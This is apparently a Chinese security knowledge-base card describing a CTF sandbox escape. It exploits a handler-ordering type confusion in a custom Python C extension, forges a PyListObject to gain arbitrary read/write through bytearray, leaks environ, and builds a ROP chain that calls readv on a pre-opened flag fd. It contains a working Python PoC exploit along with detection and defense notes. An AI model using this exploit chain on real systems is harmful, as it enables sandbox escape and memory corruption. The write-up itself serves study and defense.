---
id: binary-pwn-sandbox-escape-python-extension-handler-order-type-confusion
title: Python C 扩展 handler 排序判等缓存致 slots 顺序错位类型混淆：伪造 PyListObject 改 bytearray ob_bytes 任意读写，environ 泄栈 ROP readv 读已开 fd
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: python-c-extension-handler-order-type-confusion-arbitrary-rw
tags:
- python
- cpython
- pwn
- type-confusion
- sandbox-escape
- seccomp
- bytearray
- arbitrary-rw
- rop
- environ
- readv
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1379
  verified_at: '2026-12-18T20:46:09+08:00'
  notes: 已对照原文全文核对（原文无图，PoC 未在本机复跑）：handler 排序判等复用+slots 原序错位、bytes 数据区伪造 PyListObject 改 bytearray ob_bytes/ob_start、environ 泄栈 ROP 用 readv(1023, iov, 1) 读已开 flag fd 均与原文 exp 一致；卡内已将题目对象名泛化为 ExtObj。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-python-extension-handler-order-type-confusion/
draft: false
kb_aliases:
- Python C 扩展类型混淆
- handler 排序判等 slots 错位
- 伪造 PyListObject
- bytes 伪造 list 任意读写
- bytearray ob_bytes 覆写
- CPython 类型混淆任意读写
---

## 一句话结论

自写 Python C 扩展把传入 dict 的 key/类型缓存成 handler，但「相同 handler」按排序后的 key 判等复用、取值索引却沿用缓存里的顺序：两个 key 相同而插入顺序不同的 dict 共享 handler 后，`get(key)` 按错位索引返回 slots 值，把 int 当 list 指针解引用造成类型混淆；据此用 bytes 数据区伪造 PyListObject，改写 bytearray 的 `ob_bytes`/`ob_start` 得到任意读写，再泄 environ 得栈地址、栈上 ROP 调 `readv(1023)` 读出 sandbox 预先打开的 flag fd。

## 原理

- **扩展逻辑**：对象构造时接收一个 dict（key 为字符串，value 为 int/list/dict），按插入顺序把 value 存进对象自己的 `slots[]`，同时为「key 列表 + 类型列表」生成 handler（key 缓存）；`get(key)` 先在 handler 里查 key 的索引，再取 `slots[idx]` 并按其类型返回（int 需转成 PyLongObject，list/dict 直接当 PyObject*）。
- **缺陷**：构造新对象时，扩展先把两个 handler 各自按字典序排序，再比较排序后的 key 与类型是否相同，相同就直接复用已有 handler（连它的索引）。但对象自己的 slots 是按原插入顺序存的——于是 `{'a':..,'b':..,'c':..}` 与 `{'b':..,'a':..,'c':..}` 排序后相同、共享 handler，而 slots 顺序不同：`get('a')` 用的索引指到了另一个键的 slot 值。
- **类型混淆**：handler 里 'a' 记录为 list，扩展就把该 slot 的值当作 `PyObject*` 解引用。攻击者把 int（`id(fake)+0x20`）放到会因错位被取出的 slot，即得到指向任意地址的假 list/dict。
- **伪造 PyListObject**：bytes 对象的数据从 `id(bytes)+0x20`（ob_sval）开始且内容可控：写入 5 个 qword 构成 PyListObject `{ob_refcnt, ob_type=id(list), ob_size=0x100, ob_item, allocated}`。PoC 令 `ob_item = id(buf)+0x20`，即指向 bytearray `buf` 的 `ob_bytes` 字段（3.6 布局：refcnt 0x0/type 0x8/size 0x10/alloc 0x18/ob_bytes 0x20/ob_start 0x28/exports 0x30）。
- **任意读写**：`b.get('a')[0] = some`、`[1] = some` 通过假 list 的 list 赋值把 bytearray 对象 `some` 的地址写进 `buf.ob_bytes` 和 `buf.ob_start`；随后用 `buf` 把 `some` 的对象头改写成伪 PyByteArrayObject（ob_type=id(bytearray)、ob_size=0x1000、ob_alloc=0x1001、ob_bytes=ob_start=addr），此后 `some[:n]` 即对地址 addr 的读写窗口，每次用 `buf` 重设 ob_bytes/ob_start 即可。
- **为什么会用 bytearray 而不是 list 做窗口**：Python 里 list 的元素是指针数组，写 `a[0]=x` 只是写入一个对象指针而不是裸值；bytearray 的 `ob_bytes` 才是裸缓冲区，可任意字节读写。
- **沙箱与读 flag**：server 在用户代码前删 os 模块并把 builtins 删到只剩 `id/hex/print/range`，扩展初始化里还加了 seccomp 白名单（放行 write、readv，没有 open）；flag 预先打开、dup 到 fd 1023。builtins 名字没了时可用 `[].__class__.mro()[1].__subclasses__()` 按 `__name__` 找回 bytes/list/bytearray 类。任意读 GOT（malloc）求 libc base、读 environ 得栈地址，把 ROP 写到栈上：`readv(1023, iov, 1)` 把 flag 读入已知缓冲后 `write(1, buf, 0x1000)` 输出（iov 放在 bytes 数据区 `id(iov_struct)+0x20`）。

## 触发条件

- 目标暴露自写 Python C 扩展，其缓存/索引存在「排序后判等复用 + 原序 slots」错位缺陷，可把 int 当 list/dict 指针解引用。
- 攻击者能在沙箱内构造并传入 dict 调用对象构造与 `get`。
- 环境严格限制（删 builtins、seccomp 无 open）时仍需能通过子类遍历拿回类型对象，且敏感资源在已打开 fd 上或可读内存中。
- 已知目标 libc/二进制定位信息，或先做泄漏。

## 利用步骤

1. 逆 C 扩展：确认构造/get 逻辑；handler 用排序后比较判定相等；slots 按原插入顺序存储、get 按 handler 索引取 slots。
2. 先用 `[].__class__.mro()[1].__subclasses__()` 找回 bytes/list/bytearray 类。
3. 构造 A `{'a':[1],'b':2,'c':3}` 建立 handler（排序 a,b,c）；构造 B `{'b': id(fake_list)+0x20, 'a':[2], 'c':3}` 复用 A 的 handler → `b.get('a')` 把 B 的 slots[0]（int）当 list 解引用，得到假 list。
4. 用 bytes 写假 PyListObject：`fake_list = p64(0x10)+p64(id(list))+p64(0x100)+p64(id(buf)+0x20)+p64(id(buf))`，伪造对象位于 `id(fake_list)+0x20`。
5. `b.get('a')[0] = some; b.get('a')[1] = some` 改写 buf.ob_bytes / buf.ob_start → 用 buf 写 some 的伪 PyByteArrayObject 头 → `some[:n]` 任意读写。
6. 任意读 `malloc@got` 求 libc 基址，读 `environ` 得栈地址，把 ROP 链写到栈上。
7. ROP：`pop rdi=1023; pop rsi=id(iov_struct)+0x20; pop rdx=1; readv; pop rdi=1; pop rsi=buf; pop rdx=0x1000; write` 读出并打印 flag。

## PoC

```python
subs = [].__class__.mro()[1].__subclasses__()
for cls in subs:
    if cls.__name__ == 'bytearray': bytearray = cls
    if cls.__name__ == 'list': list = cls
    if cls.__name__ == 'bytes': bytes = cls

def p64(x):
    r = b''
    for i in range(8):
        r += bytes([x & 0xff]); x >>= 8
    return r

buf = bytearray(b'1' * 0x1000)
fake_list = p64(0x10) + p64(id(list)) + p64(0x100) + p64(id(buf) + 0x20) + p64(id(buf))
a = ExtObj({'a': [1], 'b': 2, 'c': 3})
b = ExtObj({'b': id(fake_list) + 0x20, 'a': [2], 'c': 3})   # 顺序不同，共享 a 的 handler
some = bytearray(b'2' * 0x1000)
b.get('a')[0] = some   # buf.ob_bytes = some
b.get('a')[1] = some   # buf.ob_start = some

def set_addr(addr):
    payload = p64(0x10) + p64(id(bytearray)) + p64(0x1000) + p64(0x1001) + p64(addr) + p64(addr)
    for i in range(6 * 8): buf[i] = payload[i]

def arb_read(addr, n):
    set_addr(addr); return some[:n]

def arb_write(addr, data):
    set_addr(addr)
    for i in range(len(data)): some[i] = data[i]

# libc 2.27 / python3.6 环境示例偏移
malloc = int.from_bytes(arb_read(0x9b32f8, 8), 'little')   # malloc@got
libc_base = malloc - 0x97070
stack = int.from_bytes(arb_read(0xa4f980, 8), 'little')     # environ
iov_struct = p64(0x9b4000) + p64(0x1000)                    # iovec 放在 bytes 数据区
# ROP: pop rdi;1023 | pop rsi;id(iov_struct)+0x20 | pop rdx;1 | readv(0x4208b0)
#      -> pop rdi;1 | pop rsi;0x9b4000 | pop rdx;0x1000 | write(0x4207e0)
```

## 变体与关联

- 同类别 CPython 内存利用：[[binary-pwn-sandbox-escape-cpython-load-const-oob-fake-bytearray-arbitrary-rw]]（LOAD_CONST 越界读任意对象引用 + 伪造 bytearray）、[[binary-pwn-sandbox-escape-cpython-memoryview-bufferedreader-uaf-fake-object]]（memoryview UAF）。
- 子类遍历拿回被删类：[[binary-pwn-sandbox-escape-python-jail-subclass-traversal]]。
- 变体：伪造 dict 而非 list；把假 list 的 ob_item 指向任意可写处的 PyObject* 数组即可写任意对象指针；把假 bytearray 的 ob_bytes 换成任意地址得通用读写窗口；没有 environ 时可用其他泄漏点。
- 边界：handler 复用要求排序后 key+类型完全一致（扩展实现如此才可利用）；沙箱若禁用子类遍历/禁止构造该对象则链断；seccomp 禁 readv 时需换其他已放行 syscall。

## 检测与防御

- 检测：审计 C 扩展对 handler 缓存按排序判等的代码；运行期对象 ob_type 与实际值类型不符、slots 索引越界、伪造对象头（ob_size 超大、ob_type 指向真类型）；seccomp 日志中 readv 对高 fd 的调用。
- 防御：字典 key 缓存按完整 canonical 形式（含顺序）比对，或索引与 slots 同源；seccomp 最小白名单并统一收口同类 syscall（禁 read 但放 readv 等于可读已开 fd）；flag 不要预打开在高 fd；沙箱用进程级隔离。
